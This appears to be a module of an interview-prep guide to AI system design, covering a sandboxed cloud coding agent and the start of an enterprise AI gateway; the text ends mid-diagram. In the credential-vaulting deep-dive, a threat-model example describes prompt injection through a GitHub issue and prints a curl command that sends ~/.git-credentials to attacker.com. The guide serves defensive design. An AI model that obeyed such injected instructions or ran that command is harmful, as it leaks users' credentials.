# 2027 High-Frequency AI System Design Interviews

At the Staff (L6) and Principal (L7) level in 2027, AI System Design interviews no longer reward drawing generic `[Client] -> [API] -> [LLM] -> [Vector DB]` boxes. Interviewers expect **back-of-the-envelope token & memory math, prefix-cache economics, stateful streaming mechanics, multi-tenant isolation invariants, and concrete failure-mode mitigations**.

This reference contains four complete, whiteboard-ready Staff designs covering >85% of 2027 AI Platform, Applied AI Infra, and Staff Full-Stack/Backend loops.

> **Navigation**: [00-README.md](00-README.md) | Prev: [01-FUYAO-GATEWAY-MULTI-AGENT-DEFENSE.md](01-FUYAO-GATEWAY-MULTI-AGENT-DEFENSE.md) | **Current: Module 02** | Next: [03-STAFF-BEHAVIORAL-AND-COMPENSATION-NEGOTIATION.md](03-STAFF-BEHAVIORAL-AND-COMPENSATION-NEGOTIATION.md)

---

## 0. The 45-Minute Staff Cadence & 2027 Baseline Numbers

### Time Allocation Protocol
| Window | Phase | Staff-Level Signal |
| :--- | :--- | :--- |
| **Min 00–05** | **Scope, SLOs & Non-Goals** | Pin down interactive vs. async, latency percentiles ($p_{50}/p_{99}$ TTFT & ITL), security boundary, and unit-cost ceiling |
| **Min 05–10** | **Capacity & Unit Economics Math** | Compute concurrent SSE connections (Little's Law), KV/prefix-cache hit savings, vector RAM, and egress bandwidth |
| **Min 10–18** | **API Contract & High-Level Topology** | Separate **Control Plane** from **Data Plane**; define streaming frames, idempotency keys, and storage engines |
| **Min 18–37** | **3 Hard Deep-Dives (Proactive)** | Drive into the 3 hardest bottlenecks *before* the interviewer prompts you (e.g., sandbox security, cache affinity, TOCTOU) |
| **Min 37–45** | **Failure Modes, Evals & FinOps** | Provider regional outage cascades, runaway agent loops, shadow eval regression gates, and 10x scale evolution |

### 2027 Reference Latency & Cost Constants (Memorize)
- **Frontier LLM Latency**: Interactive TTFT target $< 600\text{ ms}$ ($p_{95}$); Inter-Token Latency (ITL) $12\text{--}25\text{ ms/token}$ ($40\text{--}85\text{ tok/s}$); reasoning turns with adaptive thinking: $10\text{--}90\text{ s}$.
- **Frontier API Pricing Anchor (`claude-opus-5-5` class)**: Uncached input = `USD 4.00 / 1M tokens`, **Prompt Cache Read = `USD 0.20 / 1M tokens` (95% discount!)**, Output = `USD 20.00 / 1M tokens`. Worker tier (`claude-haiku-5-5` class): `USD 0.10 / USD 0.50` per 1M tokens.
- **Self-Hosted KV-Cache Memory Formula** (per token, FP16/BF16):
  $$\text{Bytes/Token} = 2 \times n_{\text{layers}} \times n_{\text{kv\_heads}} \times d_{\text{head}} \times \text{bytes\_per\_param}$$
- **Infrastructure Primitives**: Go/Rust idle SSE socket $\approx 16\text{ KB}$ RAM; Firecracker microVM snapshot restore $\approx 120\text{--}250\text{ ms}$; Redis Lua script single-shard throughput $\approx 80,000\text{ ops/s}$; PostgreSQL composite B-Tree lookup $\approx 0.5\text{--}2\text{ ms}$.

---

## Design 1: Cloud SWE Coding Agent (Claude Code Cloud / Codex Class)

### 1. Problem & SLOs
Design a multi-tenant cloud software engineering agent capable of cloning private enterprise repositories, navigating multi-million-line codebases, running builds/tests inside isolated environments, streaming live progress to web/CLI clients, and opening verified pull requests.
- **Scale**: $50,000$ DAU engineers; $200,000$ autonomous coding sessions/day; $15,000$ concurrent active sessions at peak.
- **SLOs**: Sandbox warm attach $< 1.5\text{ s}$ ($p_{95}$); live event stream delivery $< 150\text{ ms}$; **zero raw credential exposure** inside the agent sandbox; deterministic session pause/resume across hours.

### 2. Capacity & Token Economics Math
- **Why Naive Agent Loops Go Bankrupt ($O(N^2)$ Input Trap)**:
  Suppose an average SWE task takes $M = 40$ tool-call turns, starting with a $15\text{K}$-token prompt (system + tool schemas + `CLAUDE.md`) and appending $2.5\text{K}$ tokens of file reads/diffs per turn.
  $$\text{Total Input Tokens} = \sum_{k=1}^{40} \left(15,000 + 2,500k\right) = 40(15,000) + 2,500 \times \frac{40 \times 41}{2} = 600\text{K} + 2.05\text{M} = 2.65\text{M tokens/session}$$
  - **Without Prefix Caching** (`USD 4.00 / 1M` input): $2.65 \times 4.00 = \text{USD } 10.60$ in input tokens alone per session!
  - **With Strict Append-Only Prefix Caching** (~92% cache-read hit at `USD 0.20 / 1M`): $(0.21\text{M} \times 4.00) + (2.44\text{M} \times 0.20) = 0.84 + 0.49 = \text{USD } 1.33$ input cost (**87% cost reduction**).
- **Compute Sandbox Fleet**:
  - $15,000$ concurrent sessions; average container CPU utilization during LLM thinking wait is $< 8\%$ (bursty during `npm build` / `pytest`). With $4\times$ CPU overcommit and hard cgroup memory caps ($4\text{ GB}$/VM), $15,000 \times 4\text{ GB} = 60\text{ TB}$ cluster RAM ($\approx 120$ bare-metal `m7i.metal-48xl` hosts running Firecracker).

```html preview title="Multi-Turn Agent Prefix-Cache Tape & O(N²) Token Cost Explorer"
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<style>
  :root {
    --bg: #f8fafc; --panel: #ffffff; --panel-alt: #f1f5f9;
    --ink: #0f172a; --muted: #475569; --border: #cbd5e1;
    --accent: var(--docs-accent, #2563eb);
    --good: #059669; --warn: #d97706; --bad: #dc2626;
  }
  @media (prefers-color-scheme: dark) {
    :root:not([data-theme="light"]) {
      --bg: #0d1117; --panel: #161b22; --panel-alt: #1f2733;
      --ink: #e6edf3; --muted: #8b949e; --border: #30363d;
      --good: #3fb950; --warn: #d29922; --bad: #f85149;
    }
  }
  :root[data-theme="dark"], .dark {
    --bg: #0d1117; --panel: #161b22; --panel-alt: #1f2733;
    --ink: #e6edf3; --muted: #8b949e; --border: #30363d;
    --good: #3fb950; --warn: #d29922; --bad: #f85149;
  }
  *, *::before, *::after { box-sizing: border-box; }
  html, body {
    margin: 0; padding: 0; height: auto; overflow-x: hidden;
    background: var(--bg); color: var(--ink);
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
    font-size: 13px; line-height: 1.45;
  }
  .wrap { padding: 14px 16px; display: flex; flex-direction: column; gap: 10px; }
  .controls {
    background: var(--panel); border: 1px solid var(--border); border-radius: 10px;
    padding: 10px 12px; display: grid;
    grid-template-columns: repeat(auto-fit, minmax(min(100%, 260px), 1fr));
    gap: 10px; align-items: center;
  }
  .slider-head {
    display: flex; justify-content: space-between; font-size: 12px; color: var(--muted);
    margin-bottom: 4px; font-variant-numeric: tabular-nums;
  }
  .slider-head strong { color: var(--ink); }
  input[type="range"] { width: 100%; accent-color: var(--accent); margin: 0; cursor: pointer; }
  .toggles { display: flex; flex-wrap: wrap; gap: 6px; }
  .chip {
    appearance: none; border: 1px solid var(--border); background: var(--panel-alt);
    color: var(--ink); border-radius: 7px; padding: 5px 9px; font-size: 11.5px;
    font-weight: 600; cursor: pointer; transition: all 0.15s ease;
  }
  .chip:hover { border-color: var(--accent); }
  .chip.fault-on { background: var(--bad); color: #ffffff; border-color: var(--bad); }
  .chip.opt-on { background: var(--good); color: #ffffff; border-color: var(--good); }
  .canvas-card {
    background: var(--panel); border: 1px solid var(--border);
    border-radius: 10px; padding: 10px 12px;
  }
  .metrics {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(min(100%, 155px), 1fr));
    gap: 8px;
  }
  .kpi {
    background: var(--panel); border: 1px solid var(--border); border-radius: 8px;
    padding: 8px 10px; font-variant-numeric: tabular-nums;
  }
  .kpi .k-label { font-size: 11px; color: var(--muted); }
  .kpi .k-val { font-size: 16px; font-weight: 700; margin-top: 2px; }
  .kpi .k-sub { font-size: 11px; color: var(--muted); margin-top: 1px; }
  .good { color: var(--good); }
  .warn { color: var(--warn); }
  .bad { color: var(--bad); }
</style>
</head>
<body>
<div class="wrap">
  <div class="controls">
    <div>
      <div class="slider-head">
        <span>Agent Tool-Call Turns (M) &mdash; 15K base + 2.5K/turn</span>
        <strong id="lbl-turns">40 turns</strong>
      </div>
      <input type="range" id="rng-turns" min="1" max="60" step="1" value="40" />
    </div>
    <div>
      <div class="slider-head">
        <span>Inject Prefix-Cache Faults / Compaction</span>
        <strong id="lbl-status">Clean Append-Only</strong>
      </div>
      <div class="toggles">
        <button class="chip" id="btn-unsorted" type="button">Unsorted Tool Dict</button>
        <button class="chip" id="btn-datetime" type="button">datetime.now() in System</button>
        <button class="chip" id="btn-compact" type="button">Compaction &gt;110K</button>
      </div>
    </div>
  </div>

  <div class="canvas-card">
    <svg viewBox="0 0 860 250" width="100%" height="auto" role="img" aria-label="Prompt Prefix KV-Cache Tape and O(N^2) Cumulative Token Cost Curve">
      <!-- Top Section: Prompt Prefix Tape at Turn M -->
      <text x="14" y="19" fill="var(--ink)" font-size="12" font-weight="700" id="tape-title">Turn 40 Prompt KV-Cache Tape (115.0K Context Window)</text>
      <text x="846" y="19" text-anchor="end" fill="var(--muted)" font-size="11" id="tape-legend">Green = KV Cache Read ($0.20/1M) | Red = Uncached Compute ($4.00/1M)</text>

      <!-- Tape Segments -->
      <g id="tape-bars" transform="translate(14, 28)"></g>

      <!-- Invalidation marker -->
      <g id="break-marker" visibility="hidden">
        <line id="break-line" x1="100" y1="24" x2="100" y2="76" stroke="var(--bad)" stroke-width="2.5" stroke-dasharray="4 2" />
        <text id="break-label" x="104" y="86" fill="var(--bad)" font-size="11" font-weight="700">Prefix Hash Mutated -&gt; Downstream KV Invalidated!</text>
      </g>
      <text id="clean-label" x="14" y="86" fill="var(--good)" font-size="11" font-weight="600">Canonical Prefix Intact: tools (sorted) -&gt; system (static) -&gt; messages[1..M-1] hit GPU KV cache; only +2.5K delta prefilled.</text>

      <!-- Divider -->
      <line x1="14" y1="98" x2="846" y2="98" stroke="var(--border)" stroke-width="1" />

      <!-- Bottom Section: O(N^2) Cost Chart (Turns 1..60) -->
      <text x="14" y="116" fill="var(--ink)" font-size="12" font-weight="700">Cumulative Input Cost Across Turns 1..60: Uncached O(N&sup2;) vs Current Prefix Policy</text>

      <!-- Plot Axes -->
      <line x1="56" y1="126" x2="56" y2="226" stroke="var(--border)" stroke-width="1.2" />
      <line x1="56" y1="226" x2="836" y2="226" stroke="var(--border)" stroke-width="1.2" />
      <text x="50" y="132" text-anchor="end" fill="var(--muted)" font-size="10">$22</text>
      <text x="50" y="179" text-anchor="end" fill="var(--muted)" font-size="10">$11</text>
      <text x="50" y="226" text-anchor="end" fill="var(--muted)" font-size="10">$0</text>
      <text x="56" y="241" fill="var(--muted)" font-size="10">Turn 1</text>
      <text x="446" y="241" text-anchor="middle" fill="var(--muted)" font-size="10">Turn 30</text>
      <text x="836" y="241" text-anchor="end" fill="var(--muted)" font-size="10">Turn 60</text>

      <!-- Curves -->
      <path id="path-uncached" fill="none" stroke="var(--bad)" stroke-width="1.8" stroke-dasharray="5 3" opacity="0.75" />
      <path id="path-current" fill="none" stroke="var(--good)" stroke-width="2.6" />

      <!-- Cursor at Turn M -->
      <line id="cur-line" x1="56" y1="126" x2="56" y2="226" stroke="var(--accent)" stroke-width="1.5" stroke-dasharray="3 3" />
      <circle id="cur-dot-uncached" cx="56" cy="226" r="4" fill="var(--bad)" />
      <circle id="cur-dot-current" cx="56" cy="226" r="4.5" fill="var(--good)" />
      <text id="cur-callout" x="64" y="142" fill="var(--ink)" font-size="11" font-weight="700"></text>
    </svg>
  </div>

  <div class="metrics">
    <div class="kpi">
      <div class="k-label">Cumulative Input Tokens</div>
      <div class="k-val" id="kpi-tokens">2.65M</div>
      <div class="k-sub" id="kpi-tokens-sub">O(M&sup2;) = &Sigma;(15K + 2.5K&middot;k)</div>
    </div>
    <div class="kpi">
      <div class="k-label">KV-Cache Read Hit Rate</div>
      <div class="k-val good" id="kpi-hit">92.1%</div>
      <div class="k-sub" id="kpi-hit-sub">2.44M cached / 0.21M uncached</div>
    </div>
    <div class="kpi">
      <div class="k-label">Session Input Cost</div>
      <div class="k-val good" id="kpi-cost">$1.33</div>
      <div class="k-sub" id="kpi-cost-sub">vs $10.60 uncached (-87%)</div>
    </div>
    <div class="kpi">
      <div class="k-label">Fleet Spend (200K sessions/day)</div>
      <div class="k-val good" id="kpi-fleet">$266K / day</div>
      <div class="k-sub" id="kpi-fleet-sub">Saves $1.85M / day at Staff scale</div>
    </div>
  </div>
</div>

<script>
(function() {
  var state = { turns: 40, unsorted: false, datetime: false, compact: false };
  var TOOLS_K = 6.0;    // 6K sorted tool definitions
  var SYS_K = 9.0;      // 9K system prompt + CLAUDE.md (6K + 9K = 15K base)
  var TURN_K = 2.5;     // 2.5K appended per turn
  var PRICE_FULL = 4.0; // $4.00 / 1M
  var PRICE_CACHE = 0.20; // $0.20 / 1M

  function simulateUpTo(maxTurn) {
    var cumUncachedCost = [];
    var cumCurrentCost = [];
    var totalTokK = 0;
    var cachedTokK = 0;
    var uncachedBaselineTokK = 0;
    var historyK = 0;
    var warmPrefixK = 0; // how many K tokens are already warm in cache from prior turn
    var compactedOnce = false;

    for (var k = 1; k <= 60; k++) {
      // Uncached O(N^2) reference always grows 15 + 2.5*k
      var rawTurnK = TOOLS_K + SYS_K + TURN_K * k;
      uncachedBaselineTokK += rawTurnK;
      cumUncachedCost.push((uncachedBaselineTokK / 1000) * PRICE_FULL);

      // Current policy simulation
      historyK += TURN_K;
      var compactedThisTurn = false;
      if (state.compact && (TOOLS_K + SYS_K + historyK) > 110 && !compactedOnce) {
        // Server-side compaction summarizes history into a 12K compaction block
        historyK = 12.0;
        warmPrefixK = TOOLS_K + SYS_K; // tools + system stay cached!
        compactedOnce = true;
        compactedThisTurn = true;
      }

      var turnTotalK = TOOLS_K + SYS_K + historyK;
      var turnCachedK = 0;
      if (k === 1) {
        turnCachedK = 0;
      } else if (state.unsorted) {
        // Byte 0 invalidated every turn because dict order changes
        turnCachedK = 0;
      } else if (state.datetime) {
        // Only tools (6K) stays identical; system timestamp mutates every turn!
        turnCachedK = TOOLS_K;
      } else {
        // Clean append-only! Everything from previous turn is warm
        turnCachedK = compactedThisTurn ? warmPrefixK : (turnTotalK - TURN_K);
      }
      warmPrefixK = turnTotalK;

      if (k <= maxTurn) {
        totalTokK += turnTotalK;
        cachedTokK += turnCachedK;
      }
      var curCostSoFar = (cumCurrentCost.length ? cumCurrentCost[cumCurrentCost.length - 1] : 0) +
        (((turnTotalK - turnCachedK) / 1000) * PRICE_FULL) +
        ((turnCachedK / 1000) * PRICE_CACHE);
      cumCurrentCost.push(curCostSoFar);
    }

    // Also compute Turn M tape breakdown
    var histAtM = 0;
    var didCompactByM = false;
    for (var t = 1; t <= maxTurn; t++) {
      histAtM += TURN_K;
      if (state.compact && (TOOLS_K + SYS_K + histAtM) > 110 && !didCompactByM) {
        histAtM = 12.0;
        didCompactByM = true;
      }
    }
    var prevHistK = Math.max(0, histAtM - TURN_K);
    var baselineTokAtM = 0;
    for (var b = 1; b <= maxTurn; b++) baselineTokAtM += (TOOLS_K + SYS_K + TURN_K * b);

    return {
      cumUncachedCost: cumUncachedCost,
      cumCurrentCost: cumCurrentCost,
      totalTokK: totalTokK,
      cachedTokK: cachedTokK,
      baselineTokAtM: baselineTokAtM,
      prevHistK: prevHistK,
      didCompactByM: didCompactByM
    };
  }

  function render() {
    var M = state.turns;
    document.getElementById('lbl-turns').textContent = M + (M === 1 ? ' turn' : ' turns');

    document.getElementById('btn-unsorted').classList.toggle('fault-on', state.unsorted);
    document.getElementById('btn-datetime').classList.toggle('fault-on', state.datetime);
    document.getElementById('btn-compact').classList.toggle('opt-on', state.compact);

    var statusEl = document.getElementById('lbl-status');
    if (state.unsorted) {
      statusEl.textContent = 'FAULT: Tool Dict Byte-0 Bust';
      statusEl.className = 'bad';
    } else if (state.datetime) {
      statusEl.textContent = 'FAULT: System Timestamp Bust';
      statusEl.className = 'bad';
    } else if (state.compact) {
      statusEl.textContent = 'Append-Only + Auto-Compaction';
      statusEl.className = 'good';
    } else {
      statusEl.textContent = 'Clean Append-Only';
      statusEl.className = 'good';
    }

    var sim = simulateUpTo(M);

    // Draw Turn M Tape (width 832px)
    var tapeGroup = document.getElementById('tape-bars');
    while (tapeGroup.firstChild) tapeGroup.removeChild(tapeGroup.firstChild);

    var segs = [
      { label: 'tools (6K)', k: TOOLS_K, cached: M > 1 && !state.unsorted },
      { label: 'system (9K)', k: SYS_K, cached: M > 1 && !state.unsorted && !state.datetime },
      { label: sim.didCompactByM ? 'compacted + msgs (' + sim.prevHistK.toFixed(1) + 'K)' : 'msgs[1..' + (M - 1) + '] (' + sim.prevHistK.toFixed(1) + 'K)', k: sim.prevHistK, cached: M > 1 && !state.unsorted && !state.datetime },
      { label: 'turn ' + M + ' (+2.5K)', k: TURN_K, cached: false }
    ];
    var sumSegK = TOOLS_K + SYS_K + sim.prevHistK + TURN_K;
    document.getElementById('tape-title').textContent =
      'Turn ' + M + ' Prompt KV-Cache Tape (' + sumSegK.toFixed(1) + 'K Context Sent on Turn ' + M + ')';

    var xOff = 0;
    var totalW = 832;
    var breakX = null;
    segs.forEach(function(s) {
      if (s.k <= 0) return;
      var w = Math.max(44, (s.k / sumSegK) * totalW);
      if (xOff + w > totalW) w = totalW - xOff;
      if (!s.cached && breakX === null && M > 1 && (state.unsorted || state.datetime)) {
        breakX = 14 + xOff;
      }
      var rect = document.createElementNS('http://www.w3.org/2000/svg', 'rect');
      rect.setAttribute('x', String(xOff));
      rect.setAttribute('y', '0');
      rect.setAttribute('width', String(Math.max(4, w - 3)));
      rect.setAttribute('height', '40');
      rect.setAttribute('rx', '5');
      rect.setAttribute('fill', s.cached ? 'var(--good)' : 'var(--bad)');
      rect.setAttribute('opacity', s.cached ? '0.88' : '0.85');
      tapeGroup.appendChild(rect);

      if (w >= 62) {
        var txt = document.createElementNS('http://www.w3.org/2000/svg', 'text');
        txt.setAttribute('x', String(xOff + (w - 3) / 2));
        txt.setAttribute('y', '24');
        txt.setAttribute('text-anchor', 'middle');
        txt.setAttribute('fill', '#ffffff');
        txt.setAttribute('font-size', '11');
        txt.setAttribute('font-weight', '700');
        txt.textContent = s.label;
        tapeGroup.appendChild(txt);
      }
      xOff += w;
    });

    var breakMarker = document.getElementById('break-marker');
    var cleanLabel = document.getElementById('clean-label');
    if (breakX !== null) {
      breakMarker.setAttribute('visibility', 'visible');
      cleanLabel.setAttribute('visibility', 'hidden');
      document.getElementById('break-line').setAttribute('x1', String(breakX));
      document.getElementById('break-line').setAttribute('x2', String(breakX));
      var bLbl = document.getElementById('break-label');
      bLbl.setAttribute('x', String(Math.min(510, breakX + 6)));
      bLbl.textContent = state.unsorted
        ? 'Byte 0 Broken: Non-deterministic tool dict order busts 100% of KV cache!'
        : 'System Broken: datetime.now() mutates system block -> invalidates all message history!';
    } else {
      breakMarker.setAttribute('visibility', 'hidden');
      cleanLabel.setAttribute('visibility', 'visible');
      cleanLabel.textContent = M === 1
        ? 'Turn 1 Cold Prefill: Initial 17.5K tokens populate KV cache for Turn 2+.'
        : 'Canonical Prefix Intact: tools (sorted) -> system (static) -> prior messages read from KV cache at 95% discount ($0.20/1M).';
    }

    // Plot curves (x: 56..836 for k=1..60; y: 226..126 for $0..$22)
    var maxDollar = 22.0;
    function xFor(k) { return 56 + ((k - 1) / 59) * 780; }
    function yFor(d) { return 226 - Math.min(1, d / maxDollar) * 100; }

    var dUnc = '';
    var dCur = '';
    for (var i = 0; i < 60; i++) {
      var px = xFor(i + 1).toFixed(1);
      var pyU = yFor(sim.cumUncachedCost[i]).toFixed(1);
      var pyC = yFor(sim.cumCurrentCost[i]).toFixed(1);
      dUnc += (i === 0 ? 'M' : 'L') + px + ',' + pyU + ' ';
      dCur += (i === 0 ? 'M' : 'L') + px + ',' + pyC + ' ';
    }
    document.getElementById('path-uncached').setAttribute('d', dUnc);
    var pathCur = document.getElementById('path-current');
    pathCur.setAttribute('d', dCur);
    var hasFault = state.unsorted || state.datetime;
    pathCur.setAttribute('stroke', hasFault ? 'var(--warn)' : 'var(--good)');

    var cx = xFor(M);
    var cyU = yFor(sim.cumUncachedCost[M - 1]);
    var cyC = yFor(sim.cumCurrentCost[M - 1]);
    document.getElementById('cur-line').setAttribute('x1', String(cx));
    document.getElementById('cur-line').setAttribute('x2', String(cx));
    document.getElementById('cur-dot-uncached').setAttribute('cx', String(cx));
    document.getElementById('cur-dot-uncached').setAttribute('cy', String(cyU));
    var dotC = document.getElementById('cur-dot-current');
    dotC.setAttribute('cx', String(cx));
    dotC.setAttribute('cy', String(cyC));
    dotC.setAttribute('fill', hasFault ? 'var(--warn)' : 'var(--good)');

    var callout = document.getElementById('cur-callout');
    callout.setAttribute('x', String(cx > 620 ? cx - 8 : cx + 8));
    callout.setAttribute('text-anchor', cx > 620 ? 'end' : 'start');
    callout.textContent = 'Turn ' + M + ': $' + sim.cumCurrentCost[M - 1].toFixed(2) + ' vs $' + sim.cumUncachedCost[M - 1].toFixed(2) + ' uncached';

    // KPIs
    var hitPct = sim.totalTokK > 0 ? (sim.cachedTokK / sim.totalTokK) * 100 : 0;
    var curCost = sim.cumCurrentCost[M - 1];
    var uncCost = sim.cumUncachedCost[M - 1];
    var savePct = uncCost > 0 ? Math.round((1 - curCost / uncCost) * 100) : 0;

    document.getElementById('kpi-tokens').textContent = (sim.totalTokK / 1000).toFixed(2) + 'M';
    document.getElementById('kpi-tokens-sub').textContent = sim.didCompactByM
      ? 'Compacted from ' + (sim.baselineTokAtM / 1000).toFixed(2) + 'M raw O(M²)'
      : 'O(M²) = Σ(15K + 2.5K·k)';

    var kpiHit = document.getElementById('kpi-hit');
    kpiHit.textContent = hitPct.toFixed(1) + '%';
    kpiHit.className = 'k-val ' + (hitPct >= 75 ? 'good' : (hitPct >= 20 ? 'warn' : 'bad'));
    document.getElementById('kpi-hit-sub').textContent =
      (sim.cachedTokK / 1000).toFixed(2) + 'M cached / ' + ((sim.totalTokK - sim.cachedTokK) / 1000).toFixed(2) + 'M full-price';

    var kpiCost = document.getElementById('kpi-cost');
    kpiCost.textContent = '$' + curCost.toFixed(2);
    kpiCost.className = 'k-val ' + (hasFault ? 'bad' : 'good');
    document.getElementById('kpi-cost-sub').textContent =
      'vs $' + uncCost.toFixed(2) + ' uncached (' + (savePct >= 0 ? '-' + savePct + '%' : '0%') + ')';

    var fleetCurK = (curCost * 200000) / 1000;
    var fleetSaveK = ((uncCost - curCost) * 200000) / 1000;
    var kpiFleet = document.getElementById('kpi-fleet');
    kpiFleet.textContent = fleetCurK >= 1000 ? '$' + (fleetCurK / 1000).toFixed(2) + 'M / day' : '$' + Math.round(fleetCurK) + 'K / day';
    kpiFleet.className = 'k-val ' + (hasFault ? 'bad' : 'good');
    document.getElementById('kpi-fleet-sub').textContent = fleetSaveK >= 1000
      ? 'Saves $' + (fleetSaveK / 1000).toFixed(2) + 'M / day vs uncached'
      : 'Saves $' + Math.round(fleetSaveK) + 'K / day vs uncached';
  }

  document.getElementById('rng-turns').addEventListener('input', function(e) {
    state.turns = Number(e.target.value);
    render();
  });
  document.getElementById('btn-unsorted').addEventListener('click', function() {
    state.unsorted = !state.unsorted;
    render();
  });
  document.getElementById('btn-datetime').addEventListener('click', function() {
    state.datetime = !state.datetime;
    render();
  });
  document.getElementById('btn-compact').addEventListener('click', function() {
    state.compact = !state.compact;
    render();
  });

  render();
})();
</script>
</body>
</html>
```

### 3. Architecture Topology

```mermaid
flowchart TD
    Dev["Developer CLI / Web UI / GitHub Webhook"] --> GW["Session Gateway (SSE + WebSocket)<br/>Lossless Event Stream + Last-Event-ID"]
    GW --> Orch["Stateless Agent Orchestrator Fleet<br/>Append-Only Harness + Compaction + Outcome Loop"]
    Orch --> LLM["Frontier Reasoning Model (claude-opus-5-5)<br/>Adaptive Thinking + Prefix Cache + Eager Tool Stream"]
    Orch --> State["Session Store (PostgreSQL + Redis Streams)<br/>Encrypted Transcripts + Checkpoints"]
    Orch --> Sched["Sandbox Pool Manager<br/>Warm Firecracker Snapshot Scheduler"]

    subgraph IsolatedCompute["Per-Session Isolated Compute Zone"]
        VM["Firecracker MicroVM<br/>OverlayFS Repo Snapshot + Read/Edit/Bash/LSP"]
        Proxy["MITM Egress Proxy + Credential Vault<br/>Domain Allowlist + Header Token Substitution"]
        VM -->|"Placeholder Token Only"| Proxy
    end

    Sched --> VM
    Orch -->|"gRPC Over vsock Tool RPC"| VM
    Proxy -->|"Injected GitHub / PyPI Auth"| Ext["Allowed Hosts (GitHub, Registry, Internal Artifactory)"]
    VM --> Snap["NVMe / S3 CoW Snapshot Store<br/>Hibernate Idle Sessions"]
```

### 4. Staff Deep-Dives

1. **Append-Only Harness & Preserved Thinking Integrity**:
   - Never run the LLM orchestration loop *inside* the untrusted sandbox VM (if the agent runs `rm -rf /` or OOMs via a fork bomb, the orchestrator survives and simply respawns/rolls back the VM).
   - Keep `tools` (deterministically sorted) -> `system` -> `messages` strictly **append-only**. Never mutate earlier messages or inject live `datetime.now()` into `system`; deliver mid-session operator nudges or CI webhook updates via mid-conversation `role: "system"` entries so neither the prompt cache nor preserved `thinking` block bindings break.
   - When trajectory tokens exceed $180\text{K}$, trigger **server-side compaction** (preserving compaction blocks verbatim in history) combined with offloading large raw test logs to sandbox files that the agent inspects selectively via `Read`/`Grep`.
2. **Firecracker MicroVM Snapshots & Sub-Second Warm Attach**:
   - Cold-cloning a $6\text{ GB}$ monorepo and installing dependencies takes 3–8 minutes. Instead, a background **Repo Pre-Warmer** periodically runs `git fetch` + build-cache warmup per repository default branch and saves a **Firecracker memory + OverlayFS block snapshot**.
   - New sessions boot a Copy-on-Write (CoW) clone in **~180 ms** and run a delta `git checkout <commit>` in $<1\text{ s}$. Idle sessions (>10 min inactive) snapshot dirty OverlayFS blocks to NVMe/S3 and release RAM completely.
3. **Vault Credential Substitution at Egress (Zero Secrets in Sandbox)**:
   - Prompt injection inside a GitHub issue or malicious dependency test script can execute `env` or `curl attacker.com -d "$(cat ~/.git-credentials)"`.
   - Solution: The MicroVM has **no direct internet route**—only a virtual NIC routed to a host-side **Egress Proxy**, and holds only an opaque placeholder `GITHUB_TOKEN=vault-ref://session-991`. When `git push` connects to `github.com` (verified via domain allowlist), the Egress Proxy swaps the placeholder header with a short-lived GitHub App installation token scoped strictly to that repo's feature branches (blocking pushes to `main`).
4. **Dedicated Surgical Tools + Outcome Verification**:
   - Expose dedicated typed tools (`Read`, `Edit` exact string replacement, `Glob`, `Grep`) alongside `Bash`. Dedicated file tools produce structured diffs, avoid shell-escaping corruption, and enable `eager_input_streaming: true` for smooth UI diff rendering.
   - Before opening a PR, an independent **Outcome Grader** checks deterministic gates (`git status` clean of secrets, linter/typecheck exit code 0, new tests passing) before marking the session completed.

### 5. Key Trade-Offs
| Decision | Chosen Approach | Rejected Alternative | Why It Wins at Staff Bar |
| :--- | :--- | :--- | :--- |
| **Sandbox Isolation** | **Firecracker MicroVM** (dedicated guest kernel) | Standard Docker containers (shared host kernel) | Untrusted AI-generated code + `sudo apt`/`docker build` requires hardware virtualization boundary against container escape |
| **Orchestrator Location** | **Host/Cloud Control Plane outside VM** | Running agent Python loop inside sandbox | Prevents agent self-modification, credential theft of `ANTHROPIC_API_KEY`, and survives guest OOMs |
| **Context Scaling** | **Selective file tools + server compaction** | Stuffing entire repo into 1M context window | Full-repo stuffing burns 10x tokens, degrades multi-hop editing precision, and adds 15s TTFT |

---

## Design 2: Multi-Tenant Enterprise AI Gateway at 50,000 RPS

### 1. Problem & SLOs
Design a globally distributed multi-tenant AI Gateway serving 5,000 enterprise tenants across multiple LLM backends (Anthropic Direct, AWS Bedrock, GCP Vertex AI, and internal vLLM GPU clusters) with strict quota governance, semantic/prefix routing, fallback cascades, and real-time FinOps billing.
- **Scale**: $50,000\text{ peak RPS}$ ($70\%$ streaming SSE, $30\%$ synchronous structured/batch); average input $4,000\text{ tokens}$, average output $500\text{ tokens}$.
- **SLOs**: Gateway added p99 latency $< 8\text{ ms}$ on TTFT; $99.99\%$ gateway availability; zero noisy-neighbor cross-tenant starvation; $< 0.01\%$ billing discrepancy vs. upstream provider invoices.

### 2. Capacity & Connection Math
- **Concurrent Open SSE Connections (Little's Law)**:
  - Streaming traffic: $\lambda_{\text{stream}} = 50,000 \times 0.70 = 35,000\text{ streams/s}$.
  - Average stream duration: $W = 12\text{ s}$ (weighted mix of fast Haiku/Sonnet and long Opus reasoning streams).
  $$L_{\text{concurrent}} = 35,000 \times 12 = 420,000 \text{ simultaneous open SSE connections (1M+ during upstream slowdowns!)}$$
  - **Runtime Choice**: In Go or Rust (`tokio`), each active stream state + 32 KB ring buffer consumes $\approx 40\text{ KB}$ -> $1,000,000 \times 40\text{ KB} = 40\text{ GB}$ aggregate RAM across a 30-pod fleet (`c7g.4xlarge`), whereas thread-per-request or heavy object graphs would require $10\times$ the fleet.
- **Token Throughput & Telemetry Bandwidth**:
  - Peak token rate: $50,000 \times 4,500 = 225\text{M tokens/sec}$ across all tenants!
  - Telemetry events: $50,000\text{ completion records/sec} \times 1.2\text{ KB JSON} = 60\text{ MB/sec}$ into Kafka ($12$ partitions easily absorb this).

### 3. Architecture Topology

```mermaid
flowchart LR
    Client["Tenant SDKs and Apps"] --> Edge["Anycast L7 Load Balancer"]
    Edge --> DP["Data Plane Fleet (Go / Rust Proxy)<br/>Zero-DB Hot Path + Bounded SSE Pump"]

    subgraph Control["Control Plane (Python / FastAPI + UI)"]
        Admin["Policy, Key, and Routing Config API"]
        PG["PostgreSQL Config Store"]
        Admin --> PG
    end

    PG -.->|"CDC / Redis PubSub Snapshot"| DP
    DP -->|"Single-RTT Lua Quota Reserve and Settle"| Redis["Redis Cluster (64 Shards)<br/>Hierarchical RPM / TPM / USD Buckets"]

    DP -->|"Prefix-Sticky + EWMA Health Router"| P1["Anthropic First-Party API"]
    DP -->|"Failover / Regional Geo Pin"| P2["AWS Bedrock Mantle / GCP Vertex"]
